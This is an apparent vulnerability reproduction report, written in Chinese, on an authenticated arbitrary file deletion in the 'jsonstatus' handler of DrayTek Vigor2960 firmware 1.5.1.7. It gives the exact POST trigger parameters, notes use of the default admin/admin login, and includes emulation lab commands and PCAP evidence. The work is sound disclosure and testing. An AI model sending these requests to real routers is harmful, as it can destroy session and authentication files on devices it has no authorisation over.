# VULN-jsonstatus-usefile-delete —— DrayTek Vigor2960 1.5.1.7 认证后 `action=jsonstatus` 的 `usefile` 参数任意文件删除（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `jsonstatus` 处理器（vaddr 0x2fcc4）。它先过会话闸（0x1e0d4，任意已认证级别即可），再读 `usescript` / `usefile`，用 0xeef0 校验 `usefile`（长度 1..239、无 `..`、无反斜杠、无引号/`$&;<>|` 等控制与 shell 字符、前缀限 `/tmp/` `/var/` `/data/`）。当 `usescript` 恰为 `/etc/status_switch.sh` 时，处理器在 0x2fda4（带 `option`）或 0x30c0c（不带 `option`）调用 `remove(usefile)`
- 触发：管理员会话下 POST `/cgi-bin/mainfunction.cgi`，
  `action=jsonstatus&usescript=/etc/status_switch.sh&usefile=/tmp/w3p3_a_RV976b7db80710eb&option=wan&rtick=1`
- 可观察现象（对照 → 触发）：
  - 对照：已认证但 `usefile` 指向不存在的文件 → HTTP 200 `status:0`，两个 marker 都在
  - 上下文：同样的删除请求不带会话 Cookie → HTTP 200 `status:-10`，marker 仍在
  - 边界：`usefile=/etc/passwd` → HTTP 200 `status:-2`（路径校验拒绝），`/etc/passwd` 完好
  - 触发：已认证 + `usefile=/tmp/w3p3_a_<tag>`（内容为本次 nonce）+ `option=wan` → HTTP 200 `status:0`，该 marker 被删除（仅剩 `.lock` 文件），对照 marker `/tmp/w3p3_b_<tag>` 仍在
  - 触发 2：去掉 `option` 参数同样删除 marker C（走 0x30c0c 的另一处 `remove()`）
- 证据（本目录）：
  - `evidence/VULN-jsonstatus-usefile-delete.pcap` —— 124 帧真实 dumpcap 抓包（sha256 `df16896f0e8d2f5f9d89bc9cf8b40523ec292e5d5ce4282d843f90769bf42770`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-jsonstatus-usefile-delete.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要已认证的 web 管理会话（`SESSION_ID_VIGOR`；PoC 用固件出厂默认口令 `admin/admin` 登录，仅本地仿真环境）
- 删除受 0xeef0 校验器限制：路径前缀只能是 `/tmp/`、`/var/`、`/data/`，长度 1..239，不允许 `..`、反斜杠与控制/引号/`$&;<>|` 等字符；符号链接只删链接本身（hunt 记录）
- 删除只在 `usescript` 恰好等于 `/etc/status_switch.sh` 时发生（`usescript` 为空时不走该分支）；`json_load_lock(usefile)` 在 remove 之后，故删除不依赖 json 载入是否成功
- PoC 只删除自己创建的 marker 文件；实验前会把 `/fw/tmp/login_ip`（登录失败计数器）重置为 `{}`，避免多次探针触发锁定
- 不在本报告范围：真机；删除真实系统文件（只删 lab marker）；从 `/tmp`、`/var`、`/data` 逃逸（实测 `/etc/passwd` 被拒）

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- marker 路径在固件 chroot 内是 `/tmp/<name>`，在宿主容器命名空间里是 `/fw/tmp/<name>`；PoC 通过 `docker exec <容器> chroot /fw test -e /tmp/...` 检查存在性（`/fw/etc/passwd` 这类符号链接必须在 chroot 内解析）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-jsonstatus-usefile-delete.py" \
     --target http://127.0.0.1:18096 --cve VULN-jsonstatus-usefile-delete \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-jsonstatus-usefile-delete.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并写入两个 marker 文件内容）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-jsonstatus-usefile-delete.pcap`，124 帧，sha256 `df16896f0e8d2f5f9d89bc9cf8b40523ec292e5d5ce4282d843f90769bf42770`
- 本次运行 nonce：`RV-976b7db80710eb4ade5c3599`（见 `MANIFEST.json`；PCAP 原始字节里可检索到，出现在每个请求的 `X-Repro-Nonce` 头与 marker 路径/内容里）；`verified_at`：`2026-12-22T04:18:02Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:17:19Z`，stopped_at=`2026-12-22T04:17:27Z`，tag=`rv-VULN-jsonstatus-usefile-delete-1797913039-2544011`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-976b7db80710eb4ade5c3599`
- 复核：`capinfos evidence/VULN-jsonstatus-usefile-delete.pcap`；`grep -a 'RV-976b7db80710eb4ade5c3599' evidence/VULN-jsonstatus-usefile-delete.pcap`
- 逐流摘要（`tshark -r evidence/VULN-jsonstatus-usefile-delete.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（`get_validation_code`） | 12: 200 |
| 22 | POST `/cgi-bin/mainfunction.cgi`（`action=login`，admin/admin） | 26: 200（`Set-Cookie: SESSION_ID_VIGOR`） |
| 36 | POST（对照：`usefile=/tmp/w3p3_none_<tag>.json`） | 48: 200 `status:0` |
| 58 | POST（上下文：同样的删除请求、无会话 Cookie） | 64: 200 `status:-10` |
| 74 | POST（边界：`usefile=/etc/passwd`） | 80: 200 `status:-2` |
| 90 | POST（触发：`usefile=/tmp/w3p3_a_<tag>&option=wan`） | 102: 200 `status:0` |
| 112 | POST（触发 2：`usefile=/tmp/w3p3_c_<tag>`，无 `option`） | 120: 200 `status:0` |

（`tshark -Y http.response.code` 看到 7 个响应都是 HTTP 200，状态判定在 JSON 正文的 `status` 字段。）

### 5.2 关键响应 / 日志

- 认证：`action=login` 返回 HTTP 200 正文 `admin` 并下发 `SESSION_ID_VIGOR`（Cookie 值不写进本报告）
- 对照（`usefile=/tmp/w3p3_none_<tag>.json`）：HTTP 200 正文含 `"status": 0`；`/tmp/w3p3_a_<tag>` 与 `/tmp/w3p3_b_<tag>` 均仍在
- 上下文（无会话）：HTTP 200 正文 `{"response": {"status": -10, ...}}`；marker B 仍在
- 边界：`usefile=/etc/passwd` → HTTP 200 `{"response": {"status": -2, ...}}`；chroot 内 `test -e /etc/passwd` 为真
- 触发：HTTP 200 正文含 `"status": 0`；`docker exec <容器> chroot /fw test -e /tmp/w3p3_a_RV976b7db80710eb` → 不存在（只留 `.lock` 文件），而对照 marker `/tmp/w3p3_b_RV976b7db80710eb` 仍存在
- 触发 2（无 `option`）：`/tmp/w3p3_c_RV976b7db80710eb` → 不存在

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `SESSION_ID_VIGOR` | HTTP 200 body `admin`，带 `SESSION_ID_VIGOR` |
| 对照 | 已认证，`usefile` 指向不存在的文件 | `status:0`，marker 不删 | 200 `status:0`，A/B 均在 |
| 上下文 | 同一删除请求，无 Cookie | `status:-10`，marker 不删 | 200 `status:-10`，B 仍在 |
| 边界 | 已认证，`usefile=/etc/passwd` | `status:-2`（校验拒绝），文件不变 | 200 `status:-2`，`/etc/passwd` 仍在 |
| 触发 | 已认证，`usescript=/etc/status_switch.sh`、`usefile=/tmp/w3p3_a_<tag>`、`option=wan` | marker A 被删，marker B 仍在 | 200 `status:0`，A 不存在、B 仍在 |
| 触发 2 | 同上但不带 `option` | marker C 被删 | 200 `status:0`，C 不存在 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- 只删除 lab 自建的 marker 文件；没有删除任何真实系统文件，因此对运行期文件（`/tmp/session.json`、`/tmp/sms_phone_auth`、`/var/ubf_session.json` 等）的实际破坏效果是推断，未做破坏性验证
- 只测了路径校验器拒绝 `/etc/passwd` 与超范围路径；未穷举 0xeef0/0xafa4 的全部边界（长度 239/240、各类控制字符等在 hunt 阶段测过）
- 未测符号链接删除行为（hunt 记录：只删链接本身）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-jsonstatus-usefile-delete.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `jsonstatus` vaddr 0x2fcc4；会话闸 0x1e0d4；校验器 0xeef0 / 0xee20 / 0xafa4 / 0xee70；`remove@plt` 0xa7d0 的两处调用点 0x2fda4 与 0x30c0c；`system@plt` 0xa470 的 0x2fdc4 / 0x2fdc0
- 字符串：`/etc/status_switch.sh` @0x3b164，`'%s' '%s' json` @0x3b17c，`'%s' json` @0x3b3cc
- 相关缺陷：`VULN-usefile-json-read`（同参数的读取面）、CVE-2026-132141（同参数 1.5.1.6 的栈溢出，不同弱点）
